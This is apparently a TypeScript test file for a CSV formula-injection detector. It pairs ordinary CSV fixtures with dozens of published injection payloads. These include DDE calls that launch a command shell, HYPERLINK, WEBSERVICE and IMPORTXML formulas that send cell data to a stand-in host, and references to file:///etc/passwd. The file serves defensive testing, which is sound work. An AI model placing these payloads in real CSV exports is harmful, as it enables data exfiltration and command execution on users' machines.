/**
 * The CSV check, measured (S1, decision B2S1): every injection payload below is refused,
 * and the ordinary files it still refuses are named here, one by one, so a change that refuses one
 * more, or lets one payload through, fails by name.
 *
 * The numbers. Before (v0.22.0, A2B8's reading by comma, semicolon and bar, a signed cell refused
 * for any letter): 29 of the 45 ordinary files refused, and 4 of the 58 injection shapes passed
 * (the full-width `＝`, `＠`, `＋` and `－` that OWASP names). After pass 1: 7 of 45 refused, and
 * none of the 58 passes. After pass 2 (a `#` is an outside reference only after a quote, as
 * LibreOffice names another document; Excel, Google Sheets and Numbers reach no file with one):
 * 5 of 45 refused, and none of the 58 passes. After the fix stage (B2V7: a filler between a quote
 * and `#`, and a lone carriage return read as a row's end too): 4 more injection shapes, which
 * passed before it, a DDE with no item (which only the pipe rule refuses), and 1 more ordinary
 * file (an old Mac export): 5 of 46 refused, and none of the 63 passes.
 */
import { describe, expect, it } from "vitest";
import { csvRefusal, riskyCsv, riskyCsvCell } from "../safe-formula";

/**
 * The two sets the CSV check is measured on (S1, decision B2S1), kept in this test file because
 * `pnpm check:vendor-strings` holds every non-test file under `core/` to naming no web address. Made-up data only: no person, no
 * real number, no real host (`example.invalid` is reserved, RFC 2606).
 *
 * `ordinaryFiles`: files of the shapes people ask this product for, which a spreadsheet opens as
 * text and numbers and nothing else. `injectionPayloads`: every formula-injection payload found in a
 * published source, each written so it fires by comma, or only when the file is read by semicolon
 * (with the comma as the decimal mark) or by bar, or inside a quoted multi-line cell. Each says
 * which spreadsheet runs it, from its source; where the source does not say, "not established",
 * and the check treats it as running.
 *
 * The sources (read 2026-11-19):
 * - [OWASP] OWASP, "CSV Injection", https://owasp.org/www-community/attacks/CSV_Injection (now at
 *   community.owasp.org): a cell must not begin with `=`, `+`, `-`, `@`, a tab (0x09), a carriage
 *   return (0x0D), a line feed (0x0A), or their full-width forms `＝`, `＋`, `－`, `＠`; it names
 *   Excel and LibreOffice Calc, and no program per character.
 * - [CWE] MITRE CWE-1236, https://cwe.mitre.org/data/definitions/1236.html: `=`, `+`, `-`, `@`;
 *   "Excel, Numbers, or Calc"; "different spreadsheet products act differently".
 * - [MAUER] George Mauer, "The Absurdly Underestimated Dangers of CSV Injection" (2017),
 *   https://georgemauer.net/2017/10/07/csv-injection.html: `=2+5+cmd|' /C calc'!A0` in Excel;
 *   IMPORTXML exfiltration in Google Sheets; in Excel "any of `=`, `-`, `+`, or `@`" starts one.
 * - [PATT] PayloadsAllTheThings, "CSV Injection",
 *   https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CSV%20Injection/README.md: the
 *   DDE payloads (Office), filler characters "ignored when executed", and IMPORTXML, IMPORTRANGE,
 *   IMPORTHTML, IMPORTFEED and IMPORTDATA in Google Sheets.
 * - [NSS] NotSoSecure, "Data Exfiltration via Formula Injection",
 *   https://notsosecure.com/data-exfiltration-formula-injection/: `='file:///etc/passwd'#$passwd.A1`
 *   and WEBSERVICE in LibreOffice; IMPORTXML, IMPORTFEED, IMPORTHTML, IMPORTRANGE and IMAGE in
 *   Google Sheets.
 * - [VERA] Veracode, "Data Extraction to Command Execution CSV Injection" (2019),
 *   https://www.veracode.com/blog/secure-development/data-extraction-command-execution-csv-injection:
 *   HYPERLINK in Excel, which LibreOffice "would also interpret".
 * - [LO-REF] LibreOffice Help, "Referencing Other Sheets",
 *   https://help.libreoffice.org/latest/en-US/text/scalc/guide/cellreferences.html: another
 *   document is named "between single quotes", then `#`, then the sheet and the cell.
 * - [MS-REF] Microsoft Support, "Create an external reference (link) to a cell range in another
 *   workbook", https://support.microsoft.com/en-us/office/create-an-external-reference-link-to-a-cell-range-in-another-workbook-c98d1803-dd75-4668-ac6a-d7cca2a9b95f:
 *   `=SUM('C:\Reports\[Budget.xlsx]Annual'!C10:C25)`, the workbook in brackets, then `!`.
 * - [CR-ROWS] the cold check of 2026-11-19 (c1): the rfc4180-bis draft accepts a lone carriage
 *   return as a line break, and Excel for Mac 2008 and 2011 wrote CSVs with them; which programs
 *   read one as a row end today is not established, so a file is judged both ways.
 * Apple Numbers: no source above shows a payload running in it, so for every payload it is "not
 * established", and treated as running.
 */

/** A file a person asked for, which no spreadsheet runs anything in. */
interface OrdinaryFile {
  readonly name: string;
  readonly text: string;
}

/** Where an injection payload fires: the reading that sees it as one cell that runs. */
type Fires = "comma" | "semicolon" | "bar";

interface InjectionPayload {
  readonly name: string;
  readonly text: string;
  readonly fires: Fires;
  /** Which spreadsheets run it, from its source, or "not established". */
  readonly runs: string;
  readonly source: string;
}

const ordinaryFiles: readonly OrdinaryFile[] = [
  {
    name: "contacts, phone in the middle",
    text: "name,phone,email\nAnn Lee,+61 400 000 000,ann@example.com\nRavi Kumar,+91 98765 43210,ravi@example.com\n",
  },
  {
    name: "contacts, phone first",
    text: "phone,name\n+61 400 000 000,Ann\n+91 98765 43210,Ravi\n",
  },
  {
    name: "contacts, phone first, every cell quoted",
    text: '"phone","name"\n"+61 400 000 000","Ann"\n"+44 20 7946 0958","Oliver"\n',
  },
  {
    name: "leads, phone with brackets first",
    text: "phone,name,stage\n+1 (555) 010-0199,Bob Smith,Lead\n+1 (555) 010-0142,Cara Diaz,Won\n",
  },
  {
    name: "leads, phone first, a LinkedIn address",
    text: "phone,name,profile\n+1 555 0100,Bob,https://www.linkedin.com/in/bob-example\n",
  },
  {
    name: "contacts, phone first, a Hindi name",
    text: "phone,name\n+91 98765 43210,रवि कुमार\n+91 91234 56789,सीमा\n",
  },
  {
    name: "contacts, phone first, a name with a note in brackets",
    text: "phone,name\n+61 400 000 000,Ann (work)\n",
  },
  {
    name: "bank statement, amount first",
    text: "amount,description\n-12.50,Groceries\n+200.00,Salary\n-4.20,Coffee\n",
  },
  {
    name: "bank statement, amount last",
    text: "date,description,amount\n2026-01-02,Woolworths,-12.50\n2026-01-03,Refund,+8.00\n",
  },
  {
    name: "card statement, amount in the middle",
    text: "date,amount,merchant\n02/01/2026,-45.00,Uber *TRIP\n03/01/2026,-9.99,Spotify\n",
  },
  {
    name: "bank export, every cell quoted, thousands",
    text: '"amount","description","balance"\n"-1,234.56","ATM withdrawal","5,000.00"\n"+2,500.00","Salary","7,500.00"\n',
  },
  {
    name: "bank statement, a European file by semicolon",
    text: "Betrag;Beschreibung\n-12,50;Lebensmittel\n+1.200,00;Gehalt\n",
  },
  {
    name: "bank statement, amount first, a description in brackets",
    text: "amount,description\n-12.50,Coffee (large)\n",
  },
  {
    name: "bank statement, amount first, an invoice number",
    text: "amount,description\n-250.00,Refund for invoice #1043\n",
  },
  {
    name: "expense sheet",
    text: "Date,Category,Amount,Notes\n2026-11-01,Travel,120.00,Taxi to airport (late)\n2026-11-02,Meals,-15.00,Team lunch - refund\n",
  },
  {
    name: "expense sheet, amount first",
    text: "Amount,Category,Notes\n-120.00,Travel,Taxi to airport\n-15.00,Meals,Team lunch\n",
  },
  {
    name: "CRM export, multi-line notes with a bullet list",
    text: 'Name,Notes\nAnn,"Call notes:\n- follow up next week\n- send the deck"\n',
  },
  {
    name: "CRM export, notes with plus bullets",
    text: 'Name,Ideas\nAcme,"Ideas:\n+ webinar\n+ case study"\n',
  },
  {
    name: "CRM export, phone first, notes with a semicolon and a dash",
    text: 'phone,company,notes\n+44 20 7946 0958,Acme Ltd,"Met at expo; - interested in a pilot"\n',
  },
  {
    name: "meeting notes, multi-line, a bullet with brackets",
    text: 'Date,Notes\n2026-11-02,"Agenda:\n- budget\n- hiring (2 roles)"\n',
  },
  {
    name: "a to-do list, each task a dash",
    text: 'Task,Status\n"- buy milk",done\n"- call Ann",open\n',
  },
  {
    name: "text with a semicolon then a percentage",
    text: "Item,Comment\nQ3,Q3;-5% vs plan\n",
  },
  {
    name: "tags joined by bars",
    text: "Item,Tags\nReport,work|-urgent|home\n",
  },
  {
    name: "Hinglish, a semicolon then a discount",
    text: "naam,note\nRavi,kal milte hain; -10% discount pakka\n",
  },
  {
    name: "Hinglish, a bar then a dash",
    text: "naam,feedback\nRavi,acha|-ve points kam\n",
  },
  {
    name: "percentages, signed",
    text: "Metric,Change\nRevenue,-5%\nCost,+3.2%\n",
  },
  {
    name: "percentages, signed first",
    text: "Change,Metric\n-5%,Revenue\n+3.2%,Cost\n",
  },
  {
    name: "names with apostrophes",
    text: "Name,City\nO'Brien,Dublin\nD'Souza,Mumbai\n",
  },
  {
    name: "addresses",
    text: 'Name,Address\nAnn,"12 King St, Sydney NSW 2000"\nRavi,"Flat 4, MG Road, Bengaluru 560001"\n',
  },
  {
    name: "emails and web addresses",
    text: "email,url\nann@example.com,https://example.com/a?b=1#top\nann+news@example.com,https://example.com/\n",
  },
  {
    name: "Hindi, a phone last",
    text: "नाम,शहर,फ़ोन\nरवि,दिल्ली,+91 98765 43210\n",
  },
  {
    name: "dates in several forms",
    text: "date,what\n2026-11-19,ISO\n19/11/2026,day first\n11/19/26,month first\nNov 19 2026,words\n19 Nov 2026,words\n",
  },
  {
    name: "signed first, a dash in the text",
    text: "qty,reason\n-3,Returned - damaged box\n",
  },
  {
    name: "stock changes",
    text: "Symbol,Change\nACME,+1.25\nINIT,-0.40\n",
  },
  {
    name: "a temperature log, signed first",
    text: "temp,note,city\n-5,Cold morning,Melbourne\n+2,Mild,Hobart\n",
  },
  {
    name: "inventory, an adjustment",
    text: "SKU,Qty\nA-100,-2\nB-200,+5\n",
  },
  {
    name: "a sales pipeline",
    text: 'Deal,Value,Stage\nAcme,"$12,000",Proposal\nInit,"$3,500",Won\n',
  },
  {
    name: "signed in the middle",
    text: "name,amount,what\nAnn,-12.50,Groceries\n",
  },
  {
    name: "a recipe, a dash for none",
    text: "qty,ingredient\n-,a pinch of salt\n2,cups of flour\n",
  },
  {
    name: "a score sheet, signed first",
    text: "points,team,round\n+10,Team A,Round 1\n-5,Team B,Round 1\n",
  },
  {
    name: "time-zone offsets first",
    text: "offset,city\n-05:00,New York\n+05:30,Delhi\n",
  },
  {
    name: "coordinates",
    text: "lat,lng,place\n-33.8688,151.2093,Sydney\n",
  },
  {
    name: "a hashtag after a signed number",
    text: "change,post\n+12,#launch week\n",
  },
  {
    name: "an exclamation after a signed number",
    text: "points,note\n+5,Great job!\n",
  },
  {
    name: "a CSV with Windows line ends, signed first",
    text: "amount,description\r\n-12.50,Groceries\r\n+200.00,Salary\r\n",
  },
  {
    name: "an old Mac export with lone carriage-return line ends",
    text: "name,amount,note\rAnn,-12.50,Groceries\rBob,+200.00,Salary\r",
  },
];

/** A DDE call, as Excel runs it [MAUER] [PATT]. */
const dde = "cmd|' /C calc'!A0";

const injectionPayloads: readonly InjectionPayload[] = [
  // Fires by comma ---------------------------------------------------------------------------
  {
    name: "DDE after =",
    text: `name,note\nAnn,=2+5+${dde}\n`,
    fires: "comma",
    runs: "Excel",
    source: "MAUER, PATT",
  },
  {
    name: "DDE after +",
    text: `name,note\nAnn,+2+5+${dde}\n`,
    fires: "comma",
    runs: "Excel",
    source: "MAUER (+ starts one in Excel), PATT",
  },
  {
    name: "DDE after -",
    text: `name,note\nAnn,-2+3+${dde}\n`,
    fires: "comma",
    runs: "Excel",
    source: "MAUER (- starts one in Excel), PATT",
  },
  {
    name: "DDE after @",
    text: `name,note\nAnn,@SUM(1+1)*${dde}\n`,
    fires: "comma",
    runs: "Excel",
    source: "PATT",
  },
  {
    name: "DDE with a quoted item",
    text: "name,note\nAnn,=cmd|' /C calc'!'A1'\n",
    fires: "comma",
    runs: "Excel",
    source: "PATT",
  },
  {
    name: "DDE by rundll32",
    text: "name,note\nAnn,\"=rundll32|'URL.dll,OpenURL calc.exe'!A\"\n",
    fires: "comma",
    runs: "Excel",
    source: "PATT",
  },
  {
    name: "DDE behind arithmetic and joins",
    text: 'name,note\nAnn,"=AAAA+BBBB-CCCC&""Hello""/12345&cmd|\'/c calc.exe\'!A"\n',
    fires: "comma",
    runs: "Excel",
    source: "PATT",
  },
  {
    name: "DDE with filler characters",
    text: "name,note\nAnn,=C\u0000m\u0000D|'/c calc'!A\n",
    fires: "comma",
    runs: "Excel",
    source: "PATT",
  },
  {
    name: "DDE with filler characters, after -",
    text: "name,note\nAnn,-1+C\u200Bm\u200BD|'/c calc'!A\n",
    fires: "comma",
    runs: "not established (PATT shows filler after =)",
    source: "PATT",
  },
  {
    name: "the DDE function",
    text: 'name,note\nAnn,"=DDE(""cmd"";""/C calc"";""!A0"")"\n',
    fires: "comma",
    runs: "Excel (Office)",
    source: "PATT",
  },
  {
    name: "HYPERLINK",
    text: 'name,note\nAnn,"=HYPERLINK(""http://example.invalid/?d=""&A1,""Click"")"\n',
    fires: "comma",
    runs: "Excel, LibreOffice",
    source: "VERA",
  },
  {
    name: "HYPERLINK after +",
    text: 'name,note\nAnn,"+HYPERLINK(""http://example.invalid/"")"\n',
    fires: "comma",
    runs: "not established, treated as running",
    source: "VERA, MAUER (+ starts one)",
  },
  {
    name: "WEBSERVICE",
    text: 'name,note\nAnn,"=WEBSERVICE(""http://example.invalid/?""&A1)"\n',
    fires: "comma",
    runs: "LibreOffice; Excel not established",
    source: "NSS",
  },
  {
    name: "WEBSERVICE after -",
    text: 'name,note\nAnn,"-1+WEBSERVICE(""http://example.invalid/"")"\n',
    fires: "comma",
    runs: "not established, treated as running",
    source: "NSS",
  },
  {
    name: "IMPORTXML",
    text: 'name,note\nAnn,"=IMPORTXML(CONCAT(""http://example.invalid/?v="",CONCATENATE(A2:E2)),""//a"")"\n',
    fires: "comma",
    runs: "Google Sheets",
    source: "MAUER, NSS, PATT",
  },
  {
    name: "IMPORTFEED",
    text: 'name,note\nAnn,"=IMPORTFEED(CONCAT(""http://example.invalid/?v="",A2))"\n',
    fires: "comma",
    runs: "Google Sheets",
    source: "NSS",
  },
  {
    name: "IMPORTHTML",
    text: 'name,note\nAnn,"=IMPORTHTML(CONCAT(""http://example.invalid/?v="",A2),""table"",1)"\n',
    fires: "comma",
    runs: "Google Sheets",
    source: "NSS",
  },
  {
    name: "IMPORTRANGE",
    text: 'name,note\nAnn,"=IMPORTRANGE(""https://example.invalid/d/x"",""sheet1!A2:E2"")"\n',
    fires: "comma",
    runs: "Google Sheets",
    source: "NSS, PATT",
  },
  {
    name: "IMPORTDATA",
    text: 'name,note\nAnn,"=IMPORTDATA(""http://example.invalid/?v=""&A2)"\n',
    fires: "comma",
    runs: "Google Sheets",
    source: "PATT",
  },
  {
    name: "IMAGE",
    text: 'name,note\nAnn,"=IMAGE(""https://example.invalid/p.png"")"\n',
    fires: "comma",
    runs: "Google Sheets",
    source: "NSS",
  },
  {
    name: "LibreOffice's reference to another file",
    text: "name,note\nAnn,='file:///etc/passwd'#$passwd.A1\n",
    fires: "comma",
    runs: "LibreOffice",
    source: "NSS, LO-REF",
  },
  {
    name: "LibreOffice's reference to another file, after -",
    text: "name,note\nAnn,-1+'file:///etc/passwd'#$passwd.A1\n",
    fires: "comma",
    runs: "not established, treated as running",
    source: "NSS, LO-REF",
  },
  {
    name: "LibreOffice's reference to a file on the web",
    text: "name,note\nAnn,='http://example.invalid/x.ods'#$Sheet1.A1\n",
    fires: "comma",
    runs: "LibreOffice",
    source: "NSS (http:// in place of file:///), LO-REF",
  },
  {
    name: "Excel's reference to another workbook",
    text: String.raw`name,note
Ann,=SUM('C:\Reports\[Budget.xlsx]Annual'!C10:C25)
`,
    fires: "comma",
    runs: "Excel",
    source: "MS-REF",
  },
  {
    name: "Excel's reference to a workbook on a share",
    text: String.raw`name,note
Ann,+'\\example.invalid\share\[f.xlsx]S'!A1
`,
    fires: "comma",
    runs: "not established (MS-REF shows a local path), treated as running",
    source: "MS-REF",
  },
  {
    name: "a quoted cell that starts with a tab",
    text: 'name,note\nAnn,"\t=1+2"\n',
    fires: "comma",
    runs: "not established, treated as running",
    source: "OWASP (tab 0x09)",
  },
  {
    name: "a quoted cell that starts with a return",
    text: 'name,note\nAnn,"\r=HYPERLINK(""http://example.invalid/"")"\n',
    fires: "comma",
    runs: "not established, treated as running",
    source: "OWASP (carriage return 0x0D)",
  },
  {
    name: "a quoted cell that starts with a line feed",
    text: 'name,note\nAnn,"\n=HYPERLINK(""http://example.invalid/"")"\n',
    fires: "comma",
    runs: "not established, treated as running",
    source: "OWASP (line feed 0x0A)",
  },
  {
    name: "a full-width equals sign",
    text: 'name,note\nAnn,"＝HYPERLINK(""http://example.invalid/"")"\n',
    fires: "comma",
    runs: "not established, treated as running",
    source: "OWASP (full-width ＝)",
  },
  {
    name: "a full-width at sign",
    text: `name,note\nAnn,＠SUM(1+1)*${dde}\n`,
    fires: "comma",
    runs: "not established, treated as running",
    source: "OWASP (full-width ＠)",
  },
  {
    name: "a full-width plus, then DDE",
    text: `name,note\nAnn,＋2+5+${dde}\n`,
    fires: "comma",
    runs: "not established, treated as running",
    source: "OWASP (full-width ＋)",
  },
  {
    name: "a full-width minus, then a call in full-width letters",
    text: 'name,note\nAnn,"－1＋ＨＹＰＥＲＬＩＮＫ（""http://example.invalid/""）"\n',
    fires: "comma",
    runs: "not established, treated as running",
    source: "OWASP (full-width －)",
  },
  {
    name: "a call by a localised name, after -",
    text: 'name,note\nAnn,"-1+ГИПЕРССЫЛКА(""http://example.invalid/"")"\n',
    fires: "comma",
    runs: "not established (a localised spreadsheet's own name for HYPERLINK), treated as running",
    source: "VERA (HYPERLINK)",
  },

  // Fires only by semicolon, with the comma as the decimal mark --------------------------------
  {
    name: "DDE after a signed decimal, by semicolon",
    text: `name;note\nAnn;-1,5+${dde}\n`,
    fires: "semicolon",
    runs: "Excel in a locale that reads a CSV by semicolons",
    source: "MAUER, PATT",
  },
  {
    name: "a whole row, DDE after a signed decimal, by semicolon",
    text: `-1,5+${dde}\n`,
    fires: "semicolon",
    runs: "Excel in a locale that reads a CSV by semicolons",
    source: "MAUER, PATT",
  },
  {
    name: "DDE with filler, after a signed decimal, by semicolon",
    text: "-1,5+C\u0000m\u0000D|'/c calc'!A\n",
    fires: "semicolon",
    runs: "Excel in a locale that reads a CSV by semicolons",
    source: "PATT",
  },
  {
    name: "HYPERLINK after a signed decimal, by semicolon",
    text: '-1,5+HYPERLINK("http://example.invalid/";"Click")\n',
    fires: "semicolon",
    runs: "Excel, LibreOffice, in a locale that reads a CSV by semicolons",
    source: "VERA",
  },
  {
    name: "HYPERLINK after a plus, by semicolon",
    text: 'x,y;+HYPERLINK("http://example.invalid/")\n',
    fires: "semicolon",
    runs: "Excel, LibreOffice, in a locale that reads a CSV by semicolons",
    source: "VERA",
  },
  {
    name: "HYPERLINK with a space before its bracket, by semicolon",
    text: '-1,5+HYPERLINK ("http://example.invalid/")\n',
    fires: "semicolon",
    runs: "not established, treated as running",
    source: "VERA",
  },
  {
    name: "HYPERLINK with a filler before its bracket, by semicolon",
    text: '-1,5+HYPERLINK\u200B("http://example.invalid/")\n',
    fires: "semicolon",
    runs: "not established, treated as running",
    source: "VERA, PATT (filler)",
  },
  {
    name: "a call in full-width letters and brackets, by semicolon",
    text: '-1,5＋ＨＹＰＥＲＬＩＮＫ（"http://example.invalid/"）\n',
    fires: "semicolon",
    runs: "not established, treated as running",
    source: "OWASP (full-width forms)",
  },
  {
    name: "a call by a localised name, by semicolon",
    text: '-1,5+LIEN_HYPERTEXTE("http://example.invalid/")\n',
    fires: "semicolon",
    runs: "not established (French LibreOffice's name for HYPERLINK), treated as running",
    source: "VERA (HYPERLINK)",
  },
  {
    name: "WEBSERVICE after a signed decimal, by semicolon",
    text: '-1,5+WEBSERVICE("http://example.invalid/?"&A1)\n',
    fires: "semicolon",
    runs: "LibreOffice in a locale that reads a CSV by semicolons",
    source: "NSS",
  },
  {
    name: "IMPORTXML after a signed decimal, by semicolon",
    text: '-1,5+IMPORTXML("http://example.invalid/";"//a")\n',
    fires: "semicolon",
    runs: "not established (Google Sheets runs IMPORTXML; whether it reads a CSV by semicolon is not established)",
    source: "MAUER, NSS",
  },
  {
    name: "LibreOffice's reference to another file, by semicolon",
    text: "-1,5+'file:///etc/passwd'#$passwd.A1\n",
    fires: "semicolon",
    runs: "LibreOffice in a locale that reads a CSV by semicolons",
    source: "NSS, LO-REF",
  },
  {
    name: "LibreOffice's reference to another file, a NUL between the quote and #, by semicolon",
    text: "-1,5+'file:///etc/passwd'\u0000#$passwd.A1\n",
    fires: "semicolon",
    runs: "not established (PATT shows filler ignored in DDE; in a reference, no source says), treated as running",
    source: "NSS, LO-REF, PATT",
  },
  {
    name: "LibreOffice's reference to another file, a zero-width space between the quote and #, by semicolon",
    text: "-1,5+'file:///etc/passwd'\u200B#$passwd.A1\n",
    fires: "semicolon",
    runs: "not established (PATT shows filler ignored in DDE; in a reference, no source says), treated as running",
    source: "NSS, LO-REF, PATT",
  },
  {
    name: "HYPERLINK at the start of a row, in a file with lone carriage-return line ends",
    text: 'name,note\r=HYPERLINK("http://example.invalid/"),x\r',
    fires: "comma",
    runs: "not established (old Mac Excel wrote such files; which programs read a lone CR as a row end, no source here says), treated as running",
    source: "VERA, CR-ROWS",
  },
  {
    name: "DDE after a sign at the start of a row, in a file with lone carriage-return line ends",
    text: `name,note\r-1+${dde},x\r`,
    fires: "comma",
    runs: "not established, treated as running",
    source: "MAUER, PATT, CR-ROWS",
  },
  {
    name: "DDE with no item after the topic, by semicolon",
    text: "-1,5+cmd|' /C calc'\n",
    fires: "semicolon",
    runs: "not established (MAUER and PATT always give an item after !), treated as running",
    source: "MAUER, PATT",
  },
  {
    name: "Excel's reference to another workbook, by semicolon",
    text: String.raw`-1,5+'C:\Reports\[Budget.xlsx]Annual'!C10
`,
    fires: "semicolon",
    runs: "Excel in a locale that reads a CSV by semicolons",
    source: "MS-REF",
  },
  {
    name: "Excel's reference to a workbook's name, by semicolon",
    text: "-1,5+Budget.xlsx!Sales\n",
    fires: "semicolon",
    runs: "not established, treated as running",
    source: "MS-REF (an external reference names the workbook, then !)",
  },
  {
    name: "Excel's reference to a workbook on a share, by semicolon",
    text: String.raw`+1,5+'\\example.invalid\share\[f.xlsx]S'!A1
`,
    fires: "semicolon",
    runs: "not established, treated as running",
    source: "MS-REF",
  },
  {
    name: "a call with an equals sign after a comma cell, by semicolon",
    text: 'x,y;=HYPERLINK("http://example.invalid/";"y")\n',
    fires: "semicolon",
    runs: "Excel, LibreOffice, in a locale that reads a CSV by semicolons",
    source: "VERA",
  },
  {
    name: "a call with an at sign after a comma cell, by semicolon",
    text: `x,y;@SUM(1+1)*${dde}\n`,
    fires: "semicolon",
    runs: "Excel in a locale that reads a CSV by semicolons",
    source: "PATT",
  },
  {
    name: "inside a quoted multi-line cell, a signed call, by semicolon",
    text: 'name,notes\nAnn,"line one\n-1+HYPERLINK(""http://example.invalid/"")"\n',
    fires: "semicolon",
    runs: "not established (how a semicolon reading treats a quote inside a field), treated as running",
    source: "VERA",
  },
  {
    name: "inside a quoted multi-line cell, signed DDE, by semicolon",
    text: `name,notes\nAnn,"line one\n-1+${dde}"\n`,
    fires: "semicolon",
    runs: "not established (how a semicolon reading treats a quote inside a field), treated as running",
    source: "MAUER, PATT",
  },
  {
    name: "inside a quoted multi-line cell, an equals call, by semicolon",
    text: 'name,notes\nAnn,"line one\n=HYPERLINK(""http://example.invalid/"")"\n',
    fires: "semicolon",
    runs: "not established (how a semicolon reading treats a quote inside a field), treated as running",
    source: "VERA",
  },
  {
    name: "inside a quoted multi-line cell, a signed file reference, by semicolon",
    text: "name,notes\nAnn,\"line one\n-1+'file:///etc/passwd'#$passwd.A1\"\n",
    fires: "semicolon",
    runs: "not established (how a semicolon reading treats a quote inside a field), treated as running",
    source: "NSS, LO-REF",
  },

  // Fires only by bar ---------------------------------------------------------------------------
  {
    name: "a signed call, by bar",
    text: 'a;b|-1+HYPERLINK("http://example.invalid/")\n',
    fires: "bar",
    runs: "not established (which spreadsheet reads a CSV by bars), treated as running",
    source: "VERA",
  },
  {
    name: "a signed file reference, by bar",
    text: "a;b|-1+'file:///etc/passwd'#$passwd.A1\n",
    fires: "bar",
    runs: "not established, treated as running",
    source: "NSS, LO-REF",
  },
  {
    name: "a signed workbook reference, by bar",
    text: String.raw`a;b|+'C:\Reports\[Budget.xlsx]Annual'!C10
`,
    fires: "bar",
    runs: "not established, treated as running",
    source: "MS-REF",
  },
  {
    name: "an equals call, by bar",
    text: 'a;b|=HYPERLINK("http://example.invalid/")\n',
    fires: "bar",
    runs: "not established, treated as running",
    source: "VERA",
  },
];

/** The ordinary files still refused, and why each is: what a signed cell holds that can reach. */
const stillRefused = [
  // By comma: a cell that starts with a sign and goes on to letters, as before (unchanged).
  "a to-do list, each task a dash",
  // By semicolon, the whole row one cell that starts with a sign and holds a name before a bracket,
  // which is how a call is written: the check cannot tell "Ann (work)" from "X(...)".
  "contacts, phone first, a name with a note in brackets",
  "bank statement, amount first, a description in brackets",
  "meeting notes, multi-line, a bullet with brackets",
  // By semicolon, a `!` (Excel's reference to another workbook's name, `Budget.xlsx!Sales`).
  "an exclamation after a signed number",
];

describe("the CSV check, measured on ordinary files and on every published injection payload (S1)", () => {
  it("has at least 40 ordinary files and every payload is written to fire where it says", () => {
    expect(ordinaryFiles.length).toBeGreaterThanOrEqual(40);
    const misplaced = injectionPayloads.filter((payload) => {
      const byComma = riskyCsvCell(payload.text, ",") !== undefined;
      const bySemicolon = riskyCsvCell(payload.text, ";") !== undefined;
      if (payload.fires === "comma") return !byComma;
      if (payload.fires === "semicolon") return byComma;
      return byComma || bySemicolon;
    });
    expect(misplaced.map((payload) => payload.name)).toEqual([]);
  });

  it("lets no injection payload through", () => {
    const passed = injectionPayloads.filter(
      (payload) => riskyCsv(payload.text, "csv") === undefined
    );
    expect(passed.map((payload) => payload.name)).toEqual([]);
  });

  it("refuses only the ordinary files named here", () => {
    const refused = ordinaryFiles.filter(
      (file) => riskyCsv(file.text, "csv") !== undefined
    );
    expect(refused.map((file) => file.name).toSorted()).toEqual(
      stillRefused.toSorted()
    );
  });

  it("names, for each refusal, the reading that refused it", () => {
    const readings = ordinaryFiles
      .map((file) => csvRefusal(file.text, "csv"))
      .filter((refusal) => refusal !== undefined)
      .map((refusal) => refusal.reading);
    expect(readings.filter((reading) => reading === "comma")).toHaveLength(1);
    expect(readings.filter((reading) => reading === "semicolon")).toHaveLength(
      4
    );
  });
});
